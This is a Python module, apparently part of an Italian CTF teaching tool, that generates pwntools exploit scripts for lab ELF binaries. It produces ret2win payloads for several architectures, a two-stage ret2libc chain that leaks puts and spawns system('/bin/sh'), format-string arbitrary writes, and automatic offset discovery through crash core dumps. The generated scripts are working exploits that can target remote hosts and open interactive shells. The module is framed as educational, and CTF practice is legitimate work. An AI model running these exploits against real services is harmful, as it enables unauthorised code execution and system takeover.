"""Solutori didattici per challenge ELF di laboratorio.

Il modulo genera script pwntools a partire da assunzioni esplicite. Non esegue
mai il target durante la generazione; l'unico test automatico del flusso di
controllo è la ricerca di offset locale tramite un crash controllato.
"""

from __future__ import annotations

from pathlib import Path
from typing import Any

from .architectures import ARCHITECTURES, RET2WIN_TEMPLATE_MACHINES, architecture_profile


class ExploitGenerationError(ValueError):
    """Errore dovuto a prerequisiti mancanti o a un caso non supportato."""


def _elf_profile(binary_path: str | Path) -> dict[str, Any]:
    try:
        from elftools.elf.elffile import ELFFile
    except ImportError as exc:  # pragma: no cover - dipendenza d'installazione
        raise ExploitGenerationError(
            "pyelftools non è installato. Esegui: pip install -r requirements.txt"
        ) from exc

    path = Path(binary_path).expanduser().resolve()
    if not path.is_file():
        raise ExploitGenerationError(f"Binario non trovato: {path}")

    try:
        with path.open("rb") as stream:
            elf = ELFFile(stream)
            machine = str(elf.header.e_machine)
            bits = int(elf.elfclass)
            little = bool(elf.little_endian)
            is_pie = str(elf.header.e_type) == "ET_DYN" and any(
                str(segment.header.p_type) == "PT_INTERP" for segment in elf.iter_segments()
            )
            e_flags = int(elf.header.e_flags)
            symbols: dict[str, int] = {}
            functions: set[str] = set()
            imports: set[str] = set()
            for section_name in (".symtab", ".dynsym"):
                section = elf.get_section_by_name(section_name)
                if section is None:
                    continue
                for symbol in section.iter_symbols():
                    name = symbol.name
                    if not name:
                        continue
                    if symbol.entry.st_shndx in ("SHN_UNDEF", 0):
                        imports.add(name)
                    elif symbol.entry.st_value:
                        symbols.setdefault(name, int(symbol.entry.st_value))
                        if str(symbol.entry.st_info.type) == "STT_FUNC":
                            functions.add(name)
    except Exception as exc:
        raise ExploitGenerationError(f"Impossibile leggere l'ELF {path.name}: {exc}") from exc

    return {
        "path": str(path),
        "machine": machine,
        "bits": bits,
        "little_endian": little,
        "pie": is_pie,
        "symbols": symbols,
        "functions": functions,
        "imports": imports,
        "canary": "__stack_chk_fail" in imports,
        "e_flags": e_flags,
    }


def _validate_return_overwrite(profile: dict[str, Any], offset: int) -> None:
    if not isinstance(offset, int) or offset <= 0:
        raise ExploitGenerationError("L'offset deve essere un intero positivo.")
    if profile["machine"] not in {"EM_X86_64", "EM_386"}:
        raise ExploitGenerationError(
            f"Architettura {profile['machine']} non supportata da questi template; sono supportati x86 e x86-64."
        )
    if not profile["little_endian"]:
        raise ExploitGenerationError("I template attuali richiedono un ELF little-endian.")
    if profile["canary"]:
        raise ExploitGenerationError(
            "È stato rilevato __stack_chk_fail: un semplice overwrite del return address non basta. "
            "Serve prima studiare la protezione canary e verificare una primitiva di leak nel laboratorio."
        )


def _py_bytes(value: str) -> str:
    """Rappresentazione Python bytes sicura per prompt configurabili."""
    return repr(value.encode("utf-8"))


def build_ret2win_script(
    binary_path: str | Path,
    offset: int,
    symbol: str = "win",
    prompt: str = "",
    pie_base: int | None = None,
    align_stack: bool = False,
    address_adjustment: int = 0,
) -> str:
    """Genera un template ret2win; usa template dedicato per x86/x86-64.

    Per le altre architetture ELF note genera un harness locale generico: lo
    studente deve avere verificato offset, slot di ritorno e semantica ABI.
    """
    profile = _elf_profile(binary_path)
    if profile["machine"] not in {"EM_386", "EM_X86_64"}:
        return build_abi_ret2win_script(
            profile, offset, symbol=symbol, prompt=prompt,
            address_adjustment=address_adjustment,
        )
    _validate_return_overwrite(profile, offset)
    if symbol not in profile["functions"]:
        visible = ", ".join(sorted(name for name in profile["symbols"] if name in {"win", "print_flag", "give_shell"}))
        extra = f" Simboli candidati: {visible}." if visible else ""
        raise ExploitGenerationError(
            f"Il simbolo '{symbol}' non è presente nella symbol table leggibile.{extra} "
            "Il binario potrebbe essere stripped oppure il nome della funzione è diverso."
        )
    if profile["pie"] and pie_base is not None and pie_base < 0:
        raise ExploitGenerationError("La base PIE non può essere negativa.")

    bits = profile["bits"]
    binary_literal = repr(profile["path"])
    symbol_literal = repr(symbol)
    prompt_literal = _py_bytes(prompt)
    default_base = "None" if pie_base is None else hex(pie_base)
    align_flag_note = "" if not align_stack else " (con gadget ret per riallineare lo stack)"

    return f'''#!/usr/bin/env python3
"""Exploit didattico ret2win generato da Pwntool CTF Lab.

Uso locale:  python exploit_ret2win.py
Uso remoto:  python exploit_ret2win.py --remote challenge.example:31337
Per ELF PIE remoto: aggiungere --base 0x555555554000 (base runtime verificata).
In locale il base PIE viene letto dalle mappe del processo su Linux (/proc/PID/maps).

Assunzioni: challenge CTF autorizzata, offset verificato, funzione obiettivo
presente e nessun canary attivo. Verificare sempre i parametri nel debugger.
"""

from __future__ import annotations

import argparse
from pathlib import Path
from pwn import *

BINARY_PATH = {binary_literal}
TARGET_SYMBOL = {symbol_literal}
OFFSET = {offset}
PROMPT = {prompt_literal}  # Lasciare b"" se il programma non mostra un prompt.
DEFAULT_PIE_BASE = {default_base}
ALIGN_STACK = {align_stack!r}



def parse_remote(value: str):
    """Converte host:porta senza effettuare discovery o scansioni."""
    if ":" not in value:
        raise argparse.ArgumentTypeError("Formato richiesto: host:porta")
    host, port_text = value.rsplit(":", 1)
    try:
        port = int(port_text)
    except ValueError as exc:
        raise argparse.ArgumentTypeError("La porta deve essere numerica") from exc
    if not host or not 1 <= port <= 65535:
        raise argparse.ArgumentTypeError("Host o porta non validi")
    return host, port


def local_pie_base(pid: int) -> int:
    """Ricava il load base del binario dal mapping locale con offset file zero."""
    binary = str(Path(BINARY_PATH).resolve())
    maps_path = Path(f"/proc/{{pid}}/maps")
    if not maps_path.exists():
        log.error("Impossibile leggere /proc/PID/maps; usare Linux o adattare local_pie_base()")
    for line in maps_path.read_text(encoding="utf-8", errors="replace").splitlines():
        fields = line.split(maxsplit=5)
        if len(fields) < 6 or fields[2] != "00000000":
            continue
        mapped_path = fields[5].removesuffix(" (deleted)")
        if mapped_path == binary:
            return int(fields[0].split("-", 1)[0], 16)
    log.error("Base PIE locale non trovata in /proc/PID/maps")
    return 0


def main() -> None:
    parser = argparse.ArgumentParser(description="Ret2win didattico per una challenge CTF")
    parser.add_argument("--remote", metavar="HOST:PORT", help="Usa esclusivamente il servizio CTF indicato")
    parser.add_argument("--base", type=lambda value: int(value, 0), default=DEFAULT_PIE_BASE,
                        help="Base PIE remota; in locale viene rilevata dal mapping del processo")
    parser.add_argument("--debug", action="store_true", help="Abilita log dettagliato pwntools")
    args = parser.parse_args()

    context.binary = ELF(BINARY_PATH, checksec=False)
    context.log_level = "debug" if args.debug else "info"
    elf = context.binary

    if args.remote:
        if elf.pie and args.base is None:
            parser.error("Il binario è PIE: per un target remoto specificare --base verificata")
        if elf.pie:
            elf.address = args.base
        host, port = parse_remote(args.remote)
        io = remote(host, port, timeout=5)
    else:
        io = process([BINARY_PATH])
        if elf.pie:
            detected_base = local_pie_base(io.pid)
            if args.base is not None and args.base != detected_base:
                io.close()
                parser.error(f"--base non coincide con quella locale rilevata: {{hex(detected_base)}}")
            elf.address = detected_base

    try:
        if TARGET_SYMBOL not in elf.symbols:
            log.error(f"Simbolo non risolto: {{TARGET_SYMBOL}}. Verificare i simboli del challenge.")
        target_address = elf.symbols[TARGET_SYMBOL]
        chain = []

        # Usare questo gadget solo se l'analisi del debugger mostra un disallineamento.
        if ALIGN_STACK and context.bits == 64:
            gadget = ROP(elf).find_gadget(["ret"])
            if gadget is None:
                log.error("Gadget ret non trovato: rimuovere ALIGN_STACK oppure verificare i gadget")
            chain.append(gadget.address)
        chain.append(target_address)

        # Layout: [padding fino al return address] [eventuale ret] [win].
        payload = b"A" * OFFSET + flat(chain, word_size=context.bits)
        log.info(f"Funzione obiettivo: {{TARGET_SYMBOL}} @ {{hex(target_address)}}")
        log.info(f"Offset: {{OFFSET}} byte; payload: {{len(payload)}} byte")

        if PROMPT:
            io.sendlineafter(PROMPT, payload)
        else:
            io.sendline(payload)
        io.interactive()
    finally:
        io.close()


if __name__ == "__main__":
    main()
'''


_GENERIC_ABI_NOTES = {
    "EM_ARM": "AAPCS: controllare se la funzione salva LR nello stack; preservare il bit Thumb del simbolo.",
    "EM_AARCH64": "AAPCS64: controllare il salvataggio di X30/LR e l'allineamento SP a 16 byte.",
    "EM_MIPS": "MIPS: verificare ABI o32/n32/n64, salvataggio di RA, delay slot e inizializzazione GP per codice PIC.",
    "EM_PPC": "PowerPC: verificare il salvataggio del link register LR nel frame.",
    "EM_PPC64": "PowerPC64: verificare ELFv1/ELFv2; in ELFv1 il simbolo può identificare un function descriptor.",
    "EM_SPARC": "SPARC: register window e semantica ret/restore; l'indirizzo di ritorno può richiedere un aggiustamento manuale.",
    "EM_SPARCV9": "SPARC V9: stack bias e register window; l'indirizzo di ritorno richiede verifica manuale.",
    "EM_S390": "SystemZ: verificare il salvataggio di R14 e la linkage area ABI.",
    "EM_68K": "m68k: verificare layout dello stack e indirizzo di ritorno salvato dalla sequenza LINK/UNLK/RTS.",
    "EM_RISCV": "RISC-V: verificare il salvataggio di RA nel frame e l'eventuale uso dell'estensione compressed.",
    "EM_SH": "SuperH: verificare il salvataggio del procedure register PR nel prologo.",
}


def build_abi_ret2win_script(
    profile: dict[str, Any],
    offset: int,
    symbol: str = "win",
    prompt: str = "",
    address_adjustment: int = 0,
) -> str:
    """Genera un harness ret2win locale con packing byte-order/word-size aware.

    Non tenta di indovinare il layout dello stack. L'offset deve essere misurato
    con debugger; per ABI non convenzionali il simbolo può richiedere un adjustment.
    """
    machine = profile["machine"]
    if machine not in RET2WIN_TEMPLATE_MACHINES:
        raise ExploitGenerationError(
            f"Nessun harness ret2win generico per {machine}: ABI/controllo del flusso non configurati "
            "per questo template. È comunque disponibile la ricognizione ELF quando il formato è riconosciuto."
        )
    if not isinstance(offset, int) or offset <= 0:
        raise ExploitGenerationError("L'offset deve essere un intero positivo già verificato nel debugger.")
    bits = int(profile["bits"])
    if bits not in {32, 64}:
        raise ExploitGenerationError(f"Word size ELF non supportata dal template: {bits} bit.")
    if profile["pie"]:
        raise ExploitGenerationError(
            "Il template ABI multi-architettura richiede ELF non-PIE. Per PIE serve prima una base runtime "
            "specifica della piattaforma e una verifica del caricamento."
        )
    if profile["canary"]:
        raise ExploitGenerationError("Rilevato __stack_chk_fail: verificare prima canary e flusso di leak.")
    if symbol not in profile["functions"]:
        raise ExploitGenerationError(
            f"Il simbolo funzione '{symbol}' non è presente nella symbol table. "
            "Il binario potrebbe essere stripped o il nome potrebbe essere diverso."
        )
    target_address = int(profile["symbols"].get(symbol, 0))
    if target_address <= 0 or target_address >= (1 << bits):
        raise ExploitGenerationError("Indirizzo del simbolo fuori dall'intervallo rappresentabile dall'ELF.")
    if not isinstance(address_adjustment, int):
        raise ExploitGenerationError("L'aggiustamento indirizzo deve essere un intero.")
    adjusted = target_address + address_adjustment
    if adjusted < 0 or adjusted >= (1 << bits):
        raise ExploitGenerationError("Indirizzo obiettivo + adjustment non rappresentabile.")

    spec = architecture_profile(machine, bits, bool(profile["little_endian"]))
    endian = "little" if profile["little_endian"] else "big"
    pack_code = "I" if bits == 32 else "Q"
    binary_literal = repr(profile["path"])
    symbol_literal = repr(symbol)
    prompt_literal = _py_bytes(prompt)
    pack_literal = repr(pack_code)
    return f'''#!/usr/bin/env python3
"""Harness ret2win multi-architettura per laboratorio CTF locale.

Architettura: {spec['name']} ({bits} bit, {endian}-endian)
ABI di riferimento: {spec['abi']}
Nota ABI: {_GENERIC_ABI_NOTES.get(machine, spec['control_flow_note'])}

ATTENZIONE DIDATTICA:
- questo script NON prova automaticamente che lo slot sovrascritto sia il PC/LR/RA;
- OFFSET deve essere misurato e verificato nel debugger per questo preciso binario;
- controllare prologo/epilogo, register window, delay slot, function descriptor,
  stato Thumb, PIC/GP e possibili requisiti di allineamento;
- il template è solo locale e non accetta host o porte remoti.
"""

from __future__ import annotations

import argparse
import os
import struct
from pwn import context, log, process

LOCAL_ONLY_TEMPLATE = True
BINARY_PATH = {binary_literal}
TARGET_SYMBOL = {symbol_literal}
TARGET_ADDRESS = {target_address:#x}
ADDRESS_ADJUSTMENT = {address_adjustment}
OFFSET = {offset}
BITS = {bits}
ENDIANNESS = {endian!r}
PROMPT = {prompt_literal}


def pack_address(value: int) -> bytes:
    """Impacchetta un puntatore con word size ed endianness dell'ELF."""
    if not 0 <= value < (1 << BITS):
        raise ValueError("Indirizzo fuori dall'intervallo del puntatore")
    return struct.pack(("<" if ENDIANNESS == "little" else ">") + {pack_literal}, value)


def main() -> None:
    parser = argparse.ArgumentParser(description="Harness ret2win multi-architettura locale")
    parser.add_argument("--debug", action="store_true", help="Abilita log pwntools")
    parser.add_argument("--qemu", help="Emulatore user-mode (es. qemu-aarch64) per architettura non nativa")
    parser.add_argument("--sysroot", help="Sysroot dell'architettura target, passato a QEMU con -L")
    args = parser.parse_args()
    context.log_level = "debug" if args.debug else "info"

    target = TARGET_ADDRESS + ADDRESS_ADJUSTMENT
    packed = pack_address(target)
    payload = b"A" * OFFSET + packed
    log.info(f"Challenge locale: {{BINARY_PATH}}")
    log.info(f"Funzione: {{TARGET_SYMBOL}} @ {{hex(target)}}")
    log.info(f"Offset fornito: {{OFFSET}}; puntatore: {{BITS}} bit / {{ENDIANNESS}}-endian")
    log.warning("Verificare che il frame ripristini il registro di ritorno controllato dal payload.")

    launch = [args.qemu] if args.qemu else []
    if args.qemu and args.sysroot:
        launch.extend(["-L", args.sysroot])
    launch.append(BINARY_PATH)
    if not args.qemu and args.sysroot:
        log.warning("--sysroot ignorato perché non è stato indicato --qemu")
    io = process(launch)
    try:
        if PROMPT:
            io.sendlineafter(PROMPT, payload)
        else:
            io.sendline(payload)
        io.interactive()
    finally:
        io.close()


if __name__ == "__main__":
    main()
'''

def build_ret2libc_script(
    binary_path: str | Path,
    libc_path: str | Path,
    offset: int,
    prompt: str = "",
) -> str:
    """Genera un template two-stage ret2libc x86-64 basato su leak di puts.

    Il template è intenzionalmente limitato al classico caso CTF non-PIE con
    puts@plt/puts@got, main, pop rdi; ret e una libc corrispondente.
    """
    profile = _elf_profile(binary_path)
    _validate_return_overwrite(profile, offset)
    if profile["machine"] != "EM_X86_64" or profile["bits"] != 64:
        raise ExploitGenerationError("Il template ret2libc attuale supporta solo ELF x86-64.")
    if profile["pie"]:
        raise ExploitGenerationError(
            "Il template ret2libc richiede un binario non-PIE. Per challenge PIE occorre prima "
            "una leak del base address del binario e adattare la catena."
        )
    required_imports = {"puts"}
    if not required_imports.issubset(profile["imports"]):
        raise ExploitGenerationError("Manca l'import puts: il template richiede puts@plt e puts@got.")
    if "main" not in profile["functions"]:
        raise ExploitGenerationError("La funzione main non è disponibile per il ritorno al punto di ingresso.")

    libc = Path(libc_path).expanduser().resolve()
    if not libc.is_file():
        raise ExploitGenerationError(f"Libc non trovata: {libc}")
    libc_profile = _elf_profile(libc)
    if libc_profile["machine"] != "EM_X86_64" or not libc_profile["little_endian"]:
        raise ExploitGenerationError("La libc fornita non è una ELF x86-64 little-endian compatibile.")
    if not {"puts", "system"}.issubset(libc_profile["functions"]):
        raise ExploitGenerationError("La libc fornita non espone le funzioni puts e system nei simboli leggibili.")
    if not ({"exit", "_exit"} & libc_profile["functions"]):
        raise ExploitGenerationError("La libc fornita non espone exit o _exit.")
    return f'''#!/usr/bin/env python3
"""Template didattico ret2libc a due stadi per challenge CTF x86-64.

Flusso: leak di puts tramite puts(puts@got), calcolo base libc, chiamata system("/bin/sh").
Uso locale:  python exploit_ret2libc.py
Uso remoto:  python exploit_ret2libc.py --remote challenge.example:31337

IMPORTANTE: la libc indicata deve corrispondere esattamente a quella del target.
Il parsing della leak dipende dall'output del challenge: adattare recvline/recvuntil
se la challenge stampa banner o prompt aggiuntivi. Eseguire solo nel laboratorio.
"""

from __future__ import annotations

import argparse
from pwn import *

BINARY_PATH = {profile['path']!r}
LIBC_PATH = {str(libc)!r}
OFFSET = {offset}
PROMPT = {_py_bytes(prompt)}  # Prompt prima di ogni input; b"" se non presente.


def parse_remote(value: str):
    if ":" not in value:
        raise argparse.ArgumentTypeError("Formato richiesto: host:porta")
    host, port_text = value.rsplit(":", 1)
    try:
        port = int(port_text)
    except ValueError as exc:
        raise argparse.ArgumentTypeError("La porta deve essere numerica") from exc
    if not host or not 1 <= port <= 65535:
        raise argparse.ArgumentTypeError("Host o porta non validi")
    return host, port


def start(args):
    # In locale si precarica la libc del laboratorio; in remoto viene usata solo
    # per risolvere offset simbolici, mentre il processo gira sul server CTF.
    if args.remote:
        host, port = parse_remote(args.remote)
        return remote(host, port, timeout=5)
    env = dict(os.environ)
    env["LD_PRELOAD"] = LIBC_PATH
    return process([BINARY_PATH], env=env)


def send_payload(io, payload: bytes) -> None:
    if PROMPT:
        io.sendlineafter(PROMPT, payload)
    else:
        io.sendline(payload)


def main() -> None:
    parser = argparse.ArgumentParser(description="Ret2libc didattico a due stadi")
    parser.add_argument("--remote", metavar="HOST:PORT", help="Servizio CTF autorizzato host:porta")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()
    context.log_level = "debug" if args.debug else "info"

    elf = context.binary = ELF(BINARY_PATH, checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    rop = ROP(elf)
    pop_rdi_gadget = rop.find_gadget(["pop rdi", "ret"])
    ret_gadget = rop.find_gadget(["ret"])
    if pop_rdi_gadget is None or ret_gadget is None:
        log.error("Gadget pop rdi; ret o ret non trovato nel binario")
    if "puts" not in elf.got or "puts" not in elf.plt or "main" not in elf.symbols:
        log.error("Servono puts@got, puts@plt e main: adattare il template alla challenge")
    if "puts" not in libc.symbols or "system" not in libc.symbols:
        log.error("La libc fornita non espone puts/system nei simboli")

    pop_rdi = pop_rdi_gadget.address
    ret = ret_gadget.address
    puts_offset = libc.symbols["puts"]

    io = start(args)
    try:
        # STADIO 1: la funzione puts riceve come argomento l'indirizzo della GOT.
        stage1 = b"A" * OFFSET + flat([
            ret, pop_rdi, elf.got["puts"], elf.plt["puts"], ret, elf.symbols["main"]
        ])
        log.info("Invio primo stadio: leak di puts@libc")
        send_payload(io, stage1)

        # puts(puts@got) stampa i byte della funzione in libc fino al primo NUL.
        # In molti challenge CTF la leak occupa 6 byte; adattare se il formato differisce.
        leak_line = io.recvline(timeout=5)
        if not leak_line:
            log.error("Nessuna leak ricevuta. Verificare prompt, output e comportamento di puts.")
        leak_bytes = leak_line.rstrip(b"\\r\\n")
        if len(leak_bytes) > 8:
            log.warning("La riga di leak contiene più di 8 byte: controllare il parsing manualmente")
            leak_bytes = leak_bytes[:8]
        puts_leak = u64(leak_bytes.ljust(8, b"\\x00"))
        libc.address = puts_leak - puts_offset
        log.success(f"puts leak: {{hex(puts_leak)}}")
        log.success(f"libc base: {{hex(libc.address)}}")

        # STADIO 2: system("/bin/sh"). I gadget sono nel binario non-PIE.
        bin_sh = next(libc.search(b"/bin/sh\\x00"))
        exit_address = libc.symbols.get("exit", libc.symbols.get("_exit"))
        if exit_address is None:
            log.error("La libc non espone exit/_exit: aggiungere manualmente un return address")
        stage2 = b"A" * OFFSET + flat([
            ret, pop_rdi, bin_sh, libc.symbols["system"], ret, exit_address
        ])
        log.info("Invio secondo stadio: system('/bin/sh')")
        send_payload(io, stage2)
        io.interactive()
    finally:
        io.close()


if __name__ == "__main__":
    main()
'''


def build_format_string_write_script(
    binary_path: str | Path,
    format_offset: int,
    target_address: int,
    value: int,
    write_size: str = "short",
    prompt: str = "",
) -> str:
    """Genera uno script didattico per una scrittura format-string controllata.

    L'indice degli argomenti e l'indirizzo di destinazione devono essere ricavati
    e verificati dallo studente. Il generatore rifiuta PIE: serve un indirizzo
    assoluto stabile; per PIE occorre adattare la base runtime manualmente.
    """
    profile = _elf_profile(binary_path)
    if format_offset <= 0:
        raise ExploitGenerationError("L'indice degli argomenti della format string deve essere positivo.")
    if profile["machine"] not in {"EM_X86_64", "EM_386"} or not profile["little_endian"]:
        raise ExploitGenerationError("Il template format-string supporta solo x86/x86-64 little-endian.")
    if profile["pie"]:
        raise ExploitGenerationError(
            "Il template richiede un binario non-PIE. Per PIE ricavare il base runtime e adattare l'indirizzo."
        )
    if target_address <= 0:
        raise ExploitGenerationError("L'indirizzo di destinazione deve essere positivo.")
    if target_address >= (1 << profile["bits"]):
        raise ExploitGenerationError(f"L'indirizzo non entra nello spazio di indirizzamento a {profile['bits']} bit.")
    sizes = {"byte": 1, "short": 2, "int": 4, "long": profile["bits"] // 8}
    if write_size not in sizes:
        raise ExploitGenerationError("write_size deve essere byte, short, int oppure long.")
    max_value = (1 << (sizes[write_size] * 8)) - 1
    if value < 0 or value > max_value:
        raise ExploitGenerationError(
            f"Il valore non entra in {sizes[write_size]} byte (massimo {hex(max_value)})."
        )

    return f'''#!/usr/bin/env python3
"""Scrittura format-string didattica per una challenge CTF autorizzata.

Prerequisiti da verificare:
- esiste una chiamata vulnerabile equivalente a printf(input_utente);
- FORMAT_OFFSET è l'indice corretto degli argomenti controllati;
- TARGET_ADDRESS è un indirizzo scrivibile e stabile (binario non-PIE);
- RELRO/permessi della mappatura non impediscono la scrittura scelta.

Il generatore non indovina offset o indirizzo: devono essere verificati nel lab.
"""

from __future__ import annotations

import argparse
from pwn import *

BINARY_PATH = {profile['path']!r}
FORMAT_OFFSET = {format_offset}
TARGET_ADDRESS = {hex(target_address)}
VALUE = {hex(value)}
WRITE_SIZE = {write_size!r}
PROMPT = {_py_bytes(prompt)}


def parse_remote(value: str):
    if ":" not in value:
        raise argparse.ArgumentTypeError("Formato richiesto: host:porta")
    host, port_text = value.rsplit(":", 1)
    try:
        port = int(port_text)
    except ValueError as exc:
        raise argparse.ArgumentTypeError("La porta deve essere numerica") from exc
    if not host or not 1 <= port <= 65535:
        raise argparse.ArgumentTypeError("Host o porta non validi")
    return host, port


def main() -> None:
    parser = argparse.ArgumentParser(description="Format-string write didattica")
    parser.add_argument("--remote", metavar="HOST:PORT", help="Servizio CTF autorizzato host:porta")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()

    context.binary = ELF(BINARY_PATH, checksec=False)
    context.log_level = "debug" if args.debug else "info"
    if context.binary.pie:
        parser.error("L'ELF è PIE: questo template richiede indirizzi runtime già risolti")

    if args.remote:
        host, port = parse_remote(args.remote)
        io = remote(host, port, timeout=5)
    else:
        io = process([BINARY_PATH])

    try:
        # fmtstr_payload calcola i padding %c e le direttive %n per la scrittura.
        # WRITE_SIZE controlla la granularità (1, 2, 4 o word-size byte).
        payload = fmtstr_payload(
            FORMAT_OFFSET,
            {{TARGET_ADDRESS: VALUE}},
            write_size=WRITE_SIZE,
        )
        log.info(f"Scrittura {{VALUE}} -> {{TARGET_ADDRESS}} con offset formato {{FORMAT_OFFSET}}")
        log.info(f"Payload generato: {{len(payload)}} byte")
        if PROMPT:
            io.sendlineafter(PROMPT, payload)
        else:
            io.sendline(payload)
        io.interactive()
    finally:
        io.close()


if __name__ == "__main__":
    main()
'''

def discover_offset_local(
    binary_path: str | Path,
    bits: int,
    prompt: str = "",
    pattern_length: int = 4096,
    timeout: float = 4.0,
) -> int:
    """Cerca l'offset di overwrite in un crash locale tramite cyclic/corefile.

    La challenge viene lanciata localmente una sola volta. Nessuna connessione
    remota viene aperta. Richiede pwntools, core dump abilitati e input raggiungibile.
    """
    if bits not in {32, 64}:
        raise ExploitGenerationError("Ricerca offset supportata solo per target x86 a 32/64 bit.")
    path = Path(binary_path).expanduser().resolve()
    if not path.is_file():
        raise ExploitGenerationError(f"Binario non trovato: {path}")
    try:
        from pwn import context, cyclic, cyclic_find, process
    except ImportError as exc:  # pragma: no cover - dipendenza d'installazione
        raise ExploitGenerationError(
            "pwntools non è installato. Esegui: pip install -r requirements.txt"
        ) from exc

    word_size = 8 if bits == 64 else 4
    arch = "amd64" if bits == 64 else "i386"
    tube = None
    old_core_limit = None
    try:
        # Abilita core dump per il processo figlio quando il sistema lo consente.
        try:
            import resource
            old_core_limit = resource.getrlimit(resource.RLIMIT_CORE)
            resource.setrlimit(resource.RLIMIT_CORE, (resource.RLIM_INFINITY, resource.RLIM_INFINITY))
        except (ImportError, OSError, ValueError):
            old_core_limit = None

        with context.local(arch=arch, os="linux"):
            tube = process([str(path)])
            pattern = cyclic(pattern_length, n=word_size)
            if prompt:
                tube.sendafter(prompt.encode("utf-8"), pattern + b"\n")
            else:
                tube.sendline(pattern)
            tube.wait_for_close(timeout=timeout)
            if tube.poll() is None:
                tube.kill()
            core = tube.corefile

            # Su alcune versioni di GDB il PC contiene direttamente il pattern;
            # su altre il puntatore sovrascritto è ancora in cima allo stack.
            for register in (("rip", "eip") if bits == 64 else ("eip",)):
                value = getattr(core, register, None)
                if value is not None:
                    try:
                        found = cyclic_find(value, n=word_size)
                    except (ValueError, TypeError):
                        found = -1
                    if 0 <= found < pattern_length:
                        return int(found)

            stack_pointer = getattr(core, "rsp" if bits == 64 else "esp", None)
            if stack_pointer is not None:
                try:
                    stack_bytes = core.read(stack_pointer, word_size)
                    found = cyclic_find(stack_bytes, n=word_size)
                    if 0 <= found < pattern_length:
                        return int(found)
                except Exception:
                    pass

            raise ExploitGenerationError(
                "Crash ottenuto ma offset non ricavato automaticamente. Controllare il core dump "
                "con GDB (info registers; x/8gx $rsp) oppure aumentare la lunghezza del pattern."
            )
    except ExploitGenerationError:
        raise
    except Exception as exc:
        raise ExploitGenerationError(
            "Ricerca offset non riuscita. Verificare che il binario sia eseguibile, che il flusso "
            "raggiunga l'input e che i core dump siano abilitati. "
            f"Dettaglio: {exc}"
        ) from exc
    finally:
        if tube is not None:
            try:
                tube.close()
            except Exception:
                pass
        if old_core_limit is not None:
            try:
                import resource
                resource.setrlimit(resource.RLIMIT_CORE, old_core_limit)
            except (ImportError, OSError, ValueError):
                pass


def save_exploit_script(
    code: str,
    output_path: str | Path,
    protected_paths: tuple[str | Path, ...] = (),
) -> Path:
    """Salva lo script senza sovrascrivere accidentalmente binario o libc."""
    target = Path(output_path).expanduser().resolve()
    for protected in protected_paths:
        if protected and target == Path(protected).expanduser().resolve():
            raise ExploitGenerationError(f"Il file di output coincide con un input protetto: {target}")
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(code, encoding="utf-8")
    try:
        target.chmod(target.stat().st_mode | 0o111)
    except OSError:
        pass
    return target
